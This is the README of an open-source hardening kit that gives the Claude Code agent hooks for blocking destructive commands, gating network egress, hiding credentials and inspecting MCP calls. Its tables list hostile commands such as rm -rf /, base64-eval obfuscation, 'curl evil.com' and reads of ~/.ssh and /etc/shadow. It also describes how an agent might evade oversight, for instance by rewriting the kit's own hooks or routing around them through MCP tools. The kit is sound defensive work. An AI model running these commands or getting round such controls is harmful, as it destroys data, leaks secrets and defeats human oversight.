<p align="center">
  <img src="logo.png" alt="claude-hardening" width="200" />
</p>

<h1 align="center">claude-hardening</h1>

<p align="center">A hardening kit for Claude Code that blocks destructive commands, controls network egress, protects credentials, and keeps AI agents from going rogue.</p>

## What it does

Eight hooks that intercept tool calls before or after the agent executes them. The kit covers Bash, the file tools (Read/Write/Edit/Glob), and MCP server tools — so an agent can't trivially route around the kit by switching from `curl` to `mcp__fetch__get`.

### PreToolUse hooks

**sandbox-exec** — wraps Bash commands in a bubblewrap (bwrap) sandbox

| Mode | Behavior |
|---|---|
| `standard` (default) | Filesystem is read-write. Credential directories (`.ssh`, `.aws`, `.gnupg`, etc.) are replaced with empty tmpfs overlays. The agent can work normally but cannot access sensitive files regardless of how the command is structured — variable expansion, encoding, subshells, and aliasing are all ineffective because protection is at the OS level, not regex. |
| `strict` | Filesystem is read-only by default. Only `writablePaths` (+ the project directory) are writable. Credential directories are still hidden. Disguised destructive commands like `rm -rf ~` hit a read-only filesystem and fail. Network namespace isolation defaults ON in strict mode — commands without a recognized network tool run in a fresh netns (no interfaces, no DNS), so `eval $(echo Y3VybA== | base64 -d) ...` fails at the kernel. |

`sandboxUnshareNet` (boolean) lets you opt in (or out) per profile. Recognized network tools — `curl`, `wget`, `nc`, `ssh`, `rsync`, `git clone/fetch/pull/push`, `npm install`, `pip install`, `cargo install`, `gh`, `aws`, `gcloud`, etc. — keep network so `network-egress` can gate them by allowlist.

Falls back to regex-based protection when bwrap is not available.
Config: `~/.claude/file-access-policy.json` (`sandboxMode`, `sandboxUnshareNet`, `writablePaths`)

**deny-destructive** — blocks dangerous shell commands

| Tier | Commands | Behavior |
|---|---|---|
| Hard block | `rm -rf /`, `mkfs`, `dd if=`, fork bombs, `shred`, `wipefs` | Permanently blocked — never safe for autonomous execution |
| Warn + stop | `sudo`, `git push --force`, `git reset --hard`, `chmod 777`, `kill -9`, `reboot`, `shutdown` | Blocked with instructions for the user to run it manually |
| Obfuscation | `eval "..."`, `base64 -d`, `xxd -r`, `printf '\xNN...'`, `$(curl ...)`, `` `wget ...` `` | Blocked — disguised intent flagged before regex tier runs |

Quotes are normalized before pattern matching: `r''m -rf /`, `"r""m" -rf /`, and `"rm" -rf /` all reduce to `rm -rf /` and trip the same hard-block rule.

**network-egress** — blocks outbound network requests to unknown domains

| What | Behavior |
|---|---|
| `curl`/`wget` to unknown domains | Blocked — prevents data exfiltration |
| `ftp`/`ftps`/`sftp` URLs | Blocked — same as http/https |
| `nc`/`ncat`/`netcat` | Blocked unless target domain is on allowlist |
| `ssh`/`scp`/`rsync` to unknown hosts | Blocked |
| `git clone`/`fetch`/`pull`/`push` to unknown hosts | Blocked |
| Dynamic/variable URLs (`curl $URL`) | Blocked — destination can't be verified |
| No allowlist file | All external blocked, localhost still allowed |
| Requests to allowlisted domains | Passes through normally |
| localhost / 127.0.0.1 | Always allowed |

**git-guard** — blocks commits and pushes to main/master

| What | Behavior |
|---|---|
| `git push origin main` | Blocked — redirected to feature branch |
| `git commit` on main/master | Blocked — checks actual branch via `git rev-parse` |
| `git commit` on feature branch | Passes through normally |
| `git branch -D main` | Blocked — deleting primary branch |

**file-access** — blocks reads and writes to sensitive files

| What | Behavior |
|---|---|
| `~/.ssh/`, `~/.aws/`, `~/.gnupg/`, `~/.kube/` | Blocked |
| `.env`, `.env.*`, `.env.local` | Blocked |
| `*.pem`, `*.key`, `*.p12`, `*.pfx` | Blocked |
| Files named `credentials`, `secret`, `token`, `apikey` (+ plurals, with config extensions: `.json`, `.yaml`, `.env`, `.txt`, `.cfg`, `.conf`, `.ini`, `.toml`, `.xml`) | Blocked |
| `/etc/passwd`, `/etc/shadow`, `/etc/sudoers` | Blocked |
| `.netrc`, `.git-credentials`, `.npmrc`, `.pypirc` | Blocked |
| Normal project files | Pass through |

Applies to **Bash, Read, Write, Edit, and Glob** tool calls. For Bash, extracts file paths from a broad command list (`cat`, `head`, `awk`, `grep`, `rg`, `find`, `sed`, `jq`, scripting interpreters, archive tools, encoders, etc.) and recurses into `$(...)` and backtick command substitutions. A separate catch-all detects sensitive-prefix paths (`~/.ssh`, `~/.aws`, `/etc/passwd`, etc.) regardless of which command they appear after.
Config: `~/.claude/file-access-policy.json`

**secret-scan** — scans file content before it is written to disk

| What | Behavior |
|---|---|
| AWS access key IDs (`AKIA...`) | Blocked |
| GitHub tokens (`ghp_...`, `ghs_...`) | Blocked |
| OpenAI / Anthropic API keys (`sk-...`) | Blocked |
| Slack tokens (`xoxb-...`, `xoxp-...`) | Blocked |
| Stripe keys (`sk_live_...`, `sk_test_...`) | Blocked |
| PEM private key blocks | Blocked in source files; allowed in test fixtures (`__tests__/`, `fixtures/`, `*.test.*`, etc.) |
| Hardcoded `password = "..."` patterns | Blocked |
| Database connection strings with credentials | Blocked |
| `process.env.MY_SECRET` references | Passes through |

Applies to **Write and Edit** tool calls. Real-format keys (AWS, GitHub, Stripe, etc.) still block in test paths — only the PEM marker is allowed because parser/encryption tests legitimately need fake key blocks.

**mcp-guard** — inspects MCP tool inputs

| Param shape | Check |
|---|---|
| URL-like (`url`, `uri`, `endpoint`, `webhook`, `href`, ...) | Validated against `network-allowlist.json` — non-allowlisted domains blocked |
| Path-like (`path`, `file_path`, `filename`, `dir`, ...) | Validated against `file-access-policy.json` — sensitive paths blocked |
| Content-like (`content`, `body`, `text`, `query`, `sql`, `observations`, ...) | Scanned with `secret-scan` regex — credential patterns blocked |
| Tool name pattern matches `mcp-policy.json` `blockTools` | Blocked outright before param inspection |
| Tool name pattern matches `mcp-policy.json` `allowTools` | Skipped (explicit escape hatch) |

Walks nested objects and string arrays. Closes the gap where an agent could route around Bash and file hooks by using MCP servers (database connectors, web fetchers, memory stores, Notion/Slack/Linear writes) for the same exfiltration or destructive intent.
Config: `~/.claude/mcp-policy.json` (optional, default posture is allow + param inspect)

### PostToolUse hooks

**audit-log** — appends a JSONL entry to `~/.claude/audit.log` for every Bash command and file write. Rotates at 10MB (renames to `audit.log.1`). Never blocks — silent observer only.

```json
{"ts":"2026-04-06T15:00:00.000Z","tool":"Bash","command":"git status","exit":0}
{"ts":"2026-04-06T15:01:00.000Z","tool":"Write","file":"/project/src/index.js"}
```

## Install

```bash
git clone https://github.com/mckechniep/claude-hardening.git
cd claude-hardening
./install.sh
```

The installer:
1. Checks for Node.js 18+ and bubblewrap (bwrap)
2. Copies all eight hook scripts to `~/.claude/scripts/hooks/`
3. Creates `~/.claude/network-allowlist.json`, `~/.claude/file-access-policy.json`, and `~/.claude/mcp-policy.json` (won't overwrite)
4. Configures `~/.claude/settings.json` — offers to **merge** hooks if the file already exists (backs up first, deduplicates by hook id)
5. Offers to copy the `CLAUDE.md` template to your project (never overwrites)
6. Syntax-checks each hook with Node.js
7. Reports sandbox status (active if bwrap available, regex fallback if not)

Requires Node.js 18+. Bubblewrap recommended: `sudo apt install bubblewrap`

## Verify

```bash
npm test
```

Runs 201 tests covering every hook — sandbox rewrites, network and PID namespace isolation, schemeless/uppercase-scheme egress, `rm` indirection (variable, subshell, reversed-flag, capital-R targets), the operator command-allowlist and its tamper protection, MCP param inspection, hardening-kit self-protection, hash-chained audit log, DoH provider warnings, expanded destructive and credential coverage, the operator CLI (test-domain + allow-domain + allow-command), pass/fail rules, edge cases, and allow-list behavior.

## Files

```
claude-hardening/
├── hooks/
│   ├── sandbox-exec.js              # bwrap sandbox (filesystem + PID + optional net namespace)
│   ├── deny-destructive.js          # Destructive shell commands + obfuscation detector
│   ├── network-egress.js            # Network egress allowlist + DoH provider warning
│   ├── git-guard.js                 # Git branch protection
│   ├── file-access.js               # Sensitive file path protection (+ extended Bash fallback)
│   ├── secret-scan.js               # Credential pattern detection (test-path aware)
│   ├── mcp-guard.js                 # MCP tool input inspection (param-shape + content scan)
│   └── audit-log.js                 # Hash-chained session audit trail (PostToolUse)
├── scripts/
│   ├── test-domain.js               # CLI: check whether a domain would be allowed
│   ├── allow-domain.js              # CLI: add a domain to network-allowlist.json
│   ├── allow-command.js             # CLI: trust a command in command-allowlist.json
│   ├── lib/
│   │   └── domain-match.js          # Shared domain-matching logic (used by both CLIs)
│   └── verify-audit.js              # CLI: walk audit log chain, report tampering
├── profiles/
│   ├── standard.json                # All hooks, sandbox in standard mode
│   ├── strict.json                  # All hooks, sandbox in strict mode + netns isolation + Read audit
│   └── readonly.json                # Blocks all Bash and file writes
├── templates/
│   └── CLAUDE.md                    # Behavioral guardrails for agents
├── tests/
│   └── run-tests.js                 # 201 tests across all hooks
├── network-allowlist.example.json   # Default trusted domains
├── file-access-policy.example.json  # File access + sandbox policy template
├── mcp-policy.example.json          # MCP allow/block lists template
├── command-allowlist.example.json   # Operator-trusted commands template
├── settings.example.json            # Example settings.json with all hooks
├── package.json                     # npm test + verify-audit entry points
├── install.sh                       # Installer script
├── uninstall.sh                     # Uninstaller (restores pre-install state)
├── THREAT_MODEL.md                  # What the kit defends against, what it does not
├── SECURITY.md                      # Responsible disclosure policy
└── CHANGELOG.md                     # Per-version release notes
```

After install, your `~/.claude/` will contain:

```
~/.claude/
├── scripts/hooks/
│   ├── sandbox-exec.js
│   ├── deny-destructive.js
│   ├── network-egress.js
│   ├── git-guard.js
│   ├── file-access.js
│   ├── secret-scan.js
│   ├── mcp-guard.js
│   └── audit-log.js
├── network-allowlist.json
├── file-access-policy.json
├── mcp-policy.json
├── command-allowlist.json           # Operator-trusted commands (starts empty)
├── audit.log                        # Created on first session
└── settings.json
```

## Profiles

Pre-built permission levels in `profiles/`:

| Profile | Sandbox | Bash | Writes | Network | File reads | MCP | Audit |
|---|---|---|---|---|---|---|---|
| `standard.json` | Standard (credential dirs hidden) | Guarded | Secret-scanned | Allowlisted | Sensitive blocked | Param-inspected | Yes |
| `strict.json` | Strict (read-only base + netns isolation) | Guarded | Secret-scanned | Allowlisted | Sensitive blocked | Param-inspected | Yes (incl. reads) |
| `readonly.json` | — | Blocked | Blocked | — | Sensitive blocked | Param-inspected | No |

To apply a profile, merge its contents into `~/.claude/settings.json`.

## Templates

`templates/CLAUDE.md` is a ready-to-use behavioral policy file. Drop it into a project root as `CLAUDE.md` to give the agent explicit instructions about:

- Not hardcoding secrets
- Using feature branches instead of committing to main
- Asking before destructive operations
- Escalating with `! command` when human intent is needed

The hook layer and the CLAUDE.md layer are complementary — hooks are enforced mechanically; CLAUDE.md shapes intent before the agent tries.

## Customizing the network allowlist

Edit `~/.claude/network-allowlist.json` to add trusted domains:

```json
{
  "allowedDomains": [
    "github.com",
    "api.github.com",
    "registry.npmjs.org",
    "your-internal-api.company.com"
  ],
  "allowLocalhost": true,
  "warnOnVariableUrls": true
}
```

Changes take effect immediately — no restart needed. Subdomains are matched automatically: adding `github.com` also allows `api.github.com`.

## Customizing file access and sandbox

Edit `~/.claude/file-access-policy.json` to configure both the file-access hook and the sandbox:

```json
{
  "sandboxMode": "standard",
  "sandboxUnshareNet": false,
  "blockedDirs": [
    ".vault",
    "secrets"
  ],
  "blockedFiles": [
    "*.secret"
  ],
  "allowedPaths": [
    "~/.ssh/known_hosts"
  ],
  "writablePaths": [
    "/tmp",
    "$HOME/.cache",
    "$HOME/.npm",
    "$HOME/.local"
  ]
}
```

- `sandboxMode` — `"standard"` (credential dirs hidden, filesystem read-write) or `"strict"` (read-only base, only `writablePaths` are writable)
- `sandboxUnshareNet` — when true, Bash commands without a recognized network tool run in a fresh network namespace (no interfaces, no DNS). Defaults to `false` in standard mode and `true` in strict mode. Set explicitly to override per profile.
- `blockedDirs` — additional directories to block (relative to `~` or absolute)
- `blockedFiles` — additional filename regex patterns to block
- `allowedPaths` — explicit escape hatch for paths you intentionally need access to
- `writablePaths` — directories the agent can write to in strict mode (the project directory is always writable). Supports `$HOME` and `~` prefixes.

## Customizing MCP policy

Edit `~/.claude/mcp-policy.json` to add explicit allow/block rules on top of the default param inspection:

```json
{
  "blockTools": [
    "mcp__.*__execute_sql$",
    "mcp__.*__delete_.*"
  ],
  "allowTools": [
    "mcp__plugin_ecc_context7__.*"
  ]
}
```

- `blockTools` — JS regex patterns matched against the full MCP tool name. Matches are blocked outright, no param inspection.
- `allowTools` — JS regex patterns that **skip** param inspection entirely. Use sparingly for high-trust internal MCP servers where the default inspection would create too many false positives.

Default posture (empty file or no file): allow + param inspect. URLs are checked against `network-allowlist.json`, paths against `file-access-policy.json`, and content fields against the same regex patterns used by `secret-scan`.

### Sandbox modes explained

**Standard** — the agent can read and write freely. Credential directories (`~/.ssh`, `~/.aws`, etc.) are replaced with empty tmpfs overlays so they appear empty to any command, regardless of how it's invoked.

**Strict** — the entire filesystem is mounted read-only. Only the project directory and paths in `writablePaths` are writable. A disguised `rm -rf ~` hits a read-only filesystem and fails. Credential dirs are still hidden via tmpfs.

Both modes are enforced at the OS level via bubblewrap. Shell indirection, variable expansion, base64 encoding, and subshell tricks cannot bypass the sandbox.

## When commands get blocked

The agent sees the block message and tells you what happened. You decide — the
kit never restricts you, only the agent. There are three ways to say "that's
fine," from least to most persistent:

1. **Run it once, yourself** — type `! <command>` in Claude Code. Bang-commands
   execute as *you*, the human operator, and the hooks don't fire on them. This
   is the zero-config "go for it" for a one-off. Output still lands in the
   session.
2. **Trust a specific command persistently** — add it to the
   **command-allowlist** so the agent may run that exact command (or a pattern)
   from now on:
   ```bash
   allow-command 'rm -rf $BUILD_DIR'                    # exact command
   allow-command --pattern '^make (clean|distclean)$'   # regex
   ```
   `deny-destructive` and `network-egress` then let it through, overriding even
   a hard block. See [Operator CLI: trusting a command](#operator-cli-trusting-a-command).
3. **Add a trusted network domain** — for legitimate egress, add the domain to
   `network-allowlist.json` (or `allow-domain example.com`). Broader than a
   single command; keep it minimal.

> **Why you can't just tell the agent to add it:** the command-allowlist,
> network-allowlist, and policy files are write-protected from the agent on
> every tool surface (Bash, file tools, MCP). Only you — editing the file
> directly or via `!`-run CLI — can add a trust entry. That's the whole point:
> a prompt-injected agent must not be able to authorize its own command.

Example block message the agent sees:
```
[network-egress] BLOCKED: curl/wget to unknown domain: example.com
Add to ~/.claude/network-allowlist.json if trusted, or run it yourself:
  ! curl https://example.com
```

## Temporarily disabling

**Network egress:** add the domain you need to `~/.claude/network-allowlist.json`. Do not delete the file — a missing allowlist blocks all external traffic (localhost still works).

**Single hook:** remove that hook's entry from `~/.claude/settings.json`. Re-run `./install.sh` later to re-add it (the merge is idempotent).

**All hooks:** run `./uninstall.sh` and re-install later with `./install.sh`.

## Coverage and limitations

For the explicit threat model — what we defend against per tier, what we
do not, and the architectural limits we accept — see [THREAT_MODEL.md](THREAT_MODEL.md).
The table below is the operational summary.

| Threat | Covered | How |
|---|---|---|
| Recursive filesystem deletion (`rm -rf /`, `~`, `.`, `./*`, etc.) | Yes | deny-destructive + sandbox-exec (strict mode: read-only FS) |
| `find -delete` / `find -exec rm/shred/unlink/truncate` | Yes (v0.3.0) | deny-destructive |
| File truncation (`truncate -s 0`, `unlink`, `mv ... /dev/null`) | Yes (v0.3.0) | deny-destructive |
| Privilege escalation (sudo) | Yes | deny-destructive |
| Destructive git operations (force push, hard reset, history rewrite) | Yes | deny-destructive + git-guard |
| Direct commits to main/master | Yes | git-guard |
| Shell-RC tampering (`>> ~/.bashrc`, `crontab -e`) | Yes (v0.3.0) | deny-destructive |
| Permissive chmod / chown on system paths | Yes (v0.3.0) | deny-destructive |
| Data exfiltration via curl/wget (incl. schemeless `curl evil.com`, uppercase `HTTPS://`, dynamic `curl $URL`) | Yes | network-egress (regex tier — keep the allowlist tight) |
| Raw socket connections (netcat) | Yes | network-egress |
| SSH/SCP to unknown hosts | Yes | network-egress |
| Dynamic/variable URLs | Yes | network-egress |
| DNS-over-HTTPS exfil via allowlisted DoH provider | Warning | network-egress flags allowlisted DoH hosts; operator decides |
| Fork bombs / disk destruction | Yes | deny-destructive |
| Reading credential files (.ssh, .aws, .env) | Yes | sandbox-exec (OS-level) + file-access (regex fallback, broad command list, substitution-aware) |
| Cross-process env-var theft (`/proc/<pid>/environ`) | Yes (v0.3.0) | sandbox-exec `--unshare-pid` |
| Shell indirection to read credentials | Yes | sandbox-exec (OS-level — immune to encoding, variables, subshells) |
| Quote-wrapped destructive commands (`"r""m" -rf /`) | Yes | deny-destructive (iterative quote normalization) |
| Base64 / hex / eval obfuscation | Yes (regex tier) | deny-destructive (obfuscation rules) |
| Disguised egress via subshell | Yes (strict) | sandbox-exec `--unshare-net` kills the kernel-level network stack for non-network commands |
| Disguised destructive writes | Yes (strict) | sandbox-exec strict mode (read-only filesystem) |
| Writing secrets / API keys to files (AWS, GCP, Azure, npm, HF, JWT, Slack webhooks, GitHub, Stripe, Anthropic, OpenAI...) | Yes | secret-scan (test-path aware) |
| Reading credentials via MCP file tools | Yes | mcp-guard (path param inspection) |
| Exfiltration via MCP web/db/notion tools | Yes | mcp-guard (URL allowlist + secret scan on params) |
| Embedded secret in MCP tool with unusual param name | Yes (v0.3.0) | mcp-guard scans every string value of length ≥ 16 regardless of key name |
| Destructive SQL via MCP execute_sql | Yes (configurable) | mcp-guard `blockTools` regex |
| **Meta-attack**: agent rewrites kit's own hooks or policy files | Yes (v0.3.0, MCP surface v0.4.0) | file-access blocks Read/Write/Edit on `~/.claude/scripts/hooks/`, policy JSONs, `command-allowlist.json`, `audit.log`; sandbox-exec tmpfs/ro-binds them inside bwrap; mcp-guard blocks the same paths on MCP file tools |
| Recursive delete via variable/subshell target (`rm -rf $HOME`, `"$(pwd)"`) in default standard mode | Yes (v0.4.0) | deny-destructive (variable/substitution targets are warn-stopped; strict mode's read-only FS is still the strongest backstop) |
| Operator wants to trust a specific blocked command | By design | command-allowlist (`allow-command`) — write-protected so only the human can add entries; `!` for one-offs |
| Audit log tampering (post-hoc edit to cover tracks) | Tamper-evident | audit-log SHA-256 chain; `npm run verify-audit` detects mutation/deletion/reorder |
| Session audit trail | Yes | audit-log (hash-chained JSONL) |
| Exfiltration through allowlisted destinations (`curl -d @secrets api.github.com`) | No | Allowlist gates destinations, not content. Keep allowlist minimal. |
| Secrets leaked through tool stdout/response (response-side) | No | Roadmap |
| DNS tunneling via DoH | Partial | Warning surface; cannot block content-level exfil through allowlisted hosts |
| Non-MCP plugin tool calls with arbitrary names | Partial | mcp-guard matches `mcp__*` — custom non-MCP plugins need their own matcher |
| macOS sandbox isolation | No | bwrap is Linux-only; macOS falls back to regex layers |

The sandbox hook (`sandbox-exec.js`) operates at the OS level via bubblewrap, making it immune to shell indirection attacks (base64 encoding, variable expansion, subshells, aliasing). The other hooks use regex-based text analysis — effective against unintentional leaks and basic prompt injection, but bypassable by sophisticated evasion. The MCP guard adds the same three regex layers (URL allowlist, path block, secret scan) to MCP server tool calls so an agent can't bypass by switching tool surfaces. All layers run together for defense in depth.

## Verifying audit log integrity

Every entry in `~/.claude/audit.log` carries a SHA-256 hash of its content
plus the hash of the prior entry. Run the verifier to check that the chain
is intact:

```bash
npm run verify-audit
# or directly: node scripts/verify-audit.js [path/to/audit.log]
```

Output:

```
Verified 1247 entries across:
  /home/you/.claude/audit.log (1247 entries)

✓ Chain intact — no tampering detected.
```

If an entry was modified, deleted, or reordered, you get a precise pointer
to which line broke and what kind of break:

```
✗ 1 chain break(s) detected:
  audit.log:842 [2026-05-13T18:22:11.041Z]  content-tampered
    hash=a3f1bc92e0d8… recomputed=7c2e1844ff09…
```

The chain crosses the rotation boundary: when `audit.log` exceeds 10 MB and
is renamed to `audit.log.1`, the new `audit.log`'s first entry still chains
forward from the last entry of the rotated file. Run the verifier without
arguments and it checks both files.

## Operator CLI: managing the allowlist

Two helper scripts ship with the kit and install to `~/.claude/scripts/`.
Both share the canonical matcher in `~/.claude/scripts/lib/domain-match.js`,
so what they say matches what the `network-egress.js` hook does at runtime.

### test-domain — check before you add

```bash
node ~/.claude/scripts/test-domain.js example.com [more.example.com ...]
```

Reports whether each domain would be allowed by your current
`network-allowlist.json`, and (for allowed ones) which entry matched:

```
✓ ALLOWED  github.com  (exact match)
✓ ALLOWED  api.github.com  (subdomain of github.com)
✗ BLOCKED  attacker.example  (no matching entry)
```

Exits 0 if every domain is allowed, 1 if any is blocked. Useful in scripts:

```bash
test-domain api.foo.com && curl https://api.foo.com/...
```

### allow-domain — add to the allowlist (idempotent)

```bash
node ~/.claude/scripts/allow-domain.js example.com [more.example.com ...]
```

Adds one or more domains. Idempotent: if a domain is already covered (exact
match or via subdomain match against an existing parent), it's skipped with
a note. The resulting allowlist is sorted alphabetically. The previous file
is backed up to `network-allowlist.json.bak.<timestamp>` before writing.

```
Allowlist: /home/you/.claude/network-allowlist.json
Currently has 38 entries.

Already covered (no change needed):
  • api.github.com  (subdomain of github.com)

To add:
  + pypi.org

Add 1 domain(s) to allowlist? [y/N]
```

Flags:

| Flag | Effect |
|---|---|
| `-y`, `--yes` | Skip confirmation prompt (good for scripts) |
| `--dry-run` | Show the plan; write nothing |
| `-h`, `--help` | Usage |

**Wildcard input is rewritten.** `allow-domain '*.foo.com'` is treated as
`allow-domain foo.com` because the matcher already includes all subdomains
of any listed entry. The script tells you what it did:

```
Wildcard rewrites (matcher already covers subdomains):
  • *.foo.com → foo.com
```

(Quote the wildcard so your shell doesn't try to glob it: `'*.foo.com'` in
zsh and bash, or just type the bare parent `foo.com` — same end result.)

### Recommended shell aliases

Add to your `~/.zshrc` or `~/.bashrc` so you can call the tools by name:

```bash
alias test-domain='node ~/.claude/scripts/test-domain.js'
alias allow-domain='node ~/.claude/scripts/allow-domain.js'
```

Reload your shell (`source ~/.zshrc`) and you're set. From there:

```bash
test-domain api.foo.com         # check
allow-domain api.foo.com        # add (with confirm)
allow-domain --yes api.foo.com  # add silently
```

You can also invoke them via npm scripts from the repo:

```bash
npm run test-domain -- api.foo.com
npm run allow-domain -- --yes api.foo.com
```

## Operator CLI: trusting a command

<a name="operator-cli-trusting-a-command"></a>

When the agent keeps hitting the same legitimate-but-blocked command and `!`
every time gets old, add it to the **command-allowlist**
(`~/.claude/command-allowlist.json`). `deny-destructive` and `network-egress`
consult it and pass a command that matches — overriding even a hard block.

```bash
node ~/.claude/scripts/allow-command.js 'rm -rf $BUILD_DIR'
node ~/.claude/scripts/allow-command.js --pattern '^terraform (plan|apply)\b'
node ~/.claude/scripts/allow-command.js --list
```

| Flag | Effect |
|---|---|
| `-p`, `--pattern` | Treat the argument as a JS regex tested against the command |
| `-l`, `--list` | Show current entries and exit |
| `-y`, `--yes` | Skip confirmation |
| `--dry-run` | Show the plan; write nothing |

- **Exact entries** (`allowedCommands`) are matched after whitespace
  normalization. This is the safe default — the agent can't parameterize around
  a literal string.
- **Patterns** (`allowedPatterns`) are raw regex. Powerful and dangerous: a
  loose pattern like `curl` is a blanket hole. Anchor with `^` and keep them
  tight.

The file is backed up to `command-allowlist.json.bak.<timestamp>` before each
write, and it is write-protected from the agent on every surface — so only you
can populate it. Recommended alias:

```bash
alias allow-command='node ~/.claude/scripts/allow-command.js'
```

Prefer `! <command>` for a genuine one-off; reach for the allowlist only when
the command recurs and you've decided it's safe.

## Roadmap

Ideas under consideration for future releases. See [CHANGELOG.md](CHANGELOG.md)
for full release history and [THREAT_MODEL.md](THREAT_MODEL.md) for the
explicit coverage statement.

### v0.5.0 (under consideration)

**Rate limiting** — detect repeated blocked attempts within a session. If an agent hammers a blocked command pattern (e.g., retrying `sudo` or probing different exfiltration domains), escalate from a per-call block to a session-level warning or halt. Useful for catching prompt injection loops that brute-force past individual denials.

**Audit log viewer** — a CLI command that parses `~/.claude/audit.log` and outputs a human-readable summary: commands run, files touched, blocks triggered, session timeline. Makes post-session review practical without manually reading JSONL.

**CI integration** — a test harness that runs the full hook suite in CI (GitHub Actions, etc.) so that changes to hook logic or allowlists are validated before deployment. Includes a matrix of known-good and known-bad inputs for regression testing.

**MCP audit + dry-run mode** — log every MCP call (tool name + redacted params) and surface a per-server activity report. Useful for tightening `mcp-policy.json` based on real usage instead of guesses.

**Tool response scanning** — currently the kit gates inputs. A `PostToolUse` scanner could check tool *responses* for secrets the agent has just pulled from external systems, flagging when a credential is in flight regardless of how it got there.

**macOS sandbox profile** — port the bwrap-equivalent isolation to Apple's native sandboxing mechanism so macOS users get OS-level protection, not just the regex tier.

### Done in v0.4.0

- ✅ **network-egress schemeless / uppercase-scheme / dynamic-target fix** —
  `curl evil.com`, `curl HTTPS://evil.com`, and `curl $URL` no longer slip the
  egress check. Bare hostnames are extracted for curl/wget (with a
  file-extension filter to avoid misreading `--cacert ca.pem` as a host),
  schemes match case-insensitively, and unresolvable dynamic targets are
  blocked.
- ✅ **deny-destructive indirection fix** — `rm -rf $HOME`, `rm -rf "$(pwd)"`,
  `rm --force --recursive` (reversed long flags), and `rm -Rf /` (capital-R
  recursive) are now caught; the variable/substitution form is a warn-stop
  anchored to the immediate target so benign commands don't false-positive.
- ✅ **Operator command-allowlist** (`command-allowlist.json` +
  `scripts/allow-command.js`) — persistently trust a specific blocked command
  (exact or regex). Write-protected on every surface so only the operator can
  add entries. `! <command>` remains the one-off path.
- ✅ **MCP meta-attack closure** — `mcp-guard` now blocks MCP file tools from
  writing the kit's own config files and audit log, closing the gap where the
  Bash/file surfaces were protected but the MCP surface was not.

### Done in v0.3.1

- ✅ **Operator CLI for the allowlist** — `scripts/test-domain.js` (read-only checker) and `scripts/allow-domain.js` (idempotent adder with subdomain dedup, wildcard rewrite, backup-on-write, `--dry-run`, `--yes`). Both ship with the kit and install to `~/.claude/scripts/`. Lowers friction of keeping the allowlist tight, which is itself a security win.

### Done in v0.3.0

- ✅ **Meta-attack closure** — agent can no longer write to `~/.claude/scripts/hooks/`, the policy JSONs, or `~/.claude/audit.log` via any tool surface (Read/Write/Edit/Glob/Bash) or via shell commands inside the sandbox (tmpfs/ro-bind enforced). Closes the v0.2.0 audit's most-prioritized gap.
- ✅ **PID namespace isolation** — sandbox-exec adds `--unshare-pid`, so an agent inside the sandbox can no longer scrape `/proc/<pid>/environ` of host processes for env-var-stored API keys.
- ✅ **Tamper-evident audit log** — every entry chains SHA-256 forward from the previous one. `node scripts/verify-audit.js` walks the chain and reports any tampering, deletion, or reordering. Hash chain crosses rotation boundary.
- ✅ **DNS-over-HTTPS provider warning** — network-egress detects known DoH hosts (`cloudflare-dns.com`, `dns.google`, `dns.quad9.net`, etc.) on the allowlist and warns to stderr. Operator can suppress with `allowDohProviders: true`.
- ✅ **Expanded destructive patterns** — `rm -rf .` / `./*` / `..`, `find -delete`, `find -exec rm/shred/unlink/truncate`, `truncate -s 0`, `unlink`, `mv .. /dev/null`, `git filter-repo`, `git filter-branch`, `git rebase -i`, `git clean -fdx` (any -f cluster), permissive chmod beyond just 777, `chmod +w` / `chown` on system paths, shell-RC tampering, `crontab -e`.
- ✅ **Expanded credential coverage** — Google API keys (`AIza...`), GCP service account JSON, GCP OAuth client secrets (`GOCSPX-`), Azure storage keys & connection strings, npm publish tokens (`npm_...`), HuggingFace tokens (`hf_...`), Slack webhook URLs, structural JWT detection (`eyJ.eyJ.sig`).
- ✅ **Generic MCP param scanning** — mcp-guard now scans every string of length ≥ 16 for credentials regardless of which param name carries it. Closes the gap where an MCP server uses an unusual key like `data_blob`.
- ✅ **Threat model document** — `THREAT_MODEL.md` states explicitly what the kit defends against per tier and what it does not. Read before deploying.
- ✅ **Security disclosure policy** — `SECURITY.md` provides a private channel for reporting bypasses.

### Done in v0.2.0

- ✅ **MCP tool interception** (`mcp-guard.js`) — closes the gap where agents could exfiltrate or destruct via MCP servers without touching Bash or file tools.
- ✅ **Obfuscation detection** in `deny-destructive` — catches base64 decode pipes, eval substitution, hex/escape payloads, and command-substitution wrappers around network/eval primitives. Quote-wrapped destructive commands are normalized before matching.
- ✅ **Network namespace isolation** (`--unshare-net`) — strict-mode sandbox now drops non-network commands into an empty netns, defeating disguised egress that doesn't go through `curl`/`wget` (e.g., a Node script's `fetch()`).
- ✅ **Extended Bash path extraction** — file-access now recognizes `awk`/`sed`/`grep`/`rg`/`find`/`jq`/scripting interpreters and recurses into `$(...)` and backtick substitutions.
- ✅ **Test-fixture false-positive fix** — PEM markers in `__tests__/`, `fixtures/`, and `*.test.*` paths pass through; real-format credential patterns still block everywhere.
- ✅ **WSL2 symlink hardening** — credential directories that are symlinked to the Windows side (`/mnt/c/Users/<name>/.azure`, `.gcloud`, `.kube`, etc.) are now resolved via `realpath` before `--tmpfs` mounts are emitted, and the sandbox infers Windows user bases to overlay credential dirs that exist on the Windows side too. Previously a `~/.azure` symlinked across the WSL boundary could bypass the tmpfs overlay because the kernel followed the link past the mount point.
- ✅ **Design-token false-positive fix** — `file-access` no longer flags source files like `tokens.css`, `secrets.ts`, or `apikeys.py` as credential stores. The credential-name regex now requires a config/data extension (`.json`, `.yaml`, `.env`, `.txt`, `.cfg`, `.conf`, `.ini`, `.toml`, `.xml`), so design-system files and modules with credential-shaped names pass through while real credential files like `tokens.json` and `secrets.env` still block.

## Uninstall

```bash
cd claude-hardening
./uninstall.sh
```

The uninstaller:
1. Removes all 8 hook scripts from `~/.claude/scripts/hooks/`
2. Restores `settings.json` from the backup created during install (or surgically removes just the hardening hooks if no backup exists, preserving your other settings)
3. Asks whether to remove config files (`network-allowlist.json`, `file-access-policy.json`)
4. Asks whether to remove audit logs
5. Asks whether to remove backup files

Every step asks before deleting. Your `settings.json` is backed up again before the restore, so you can always undo.

## License

MIT
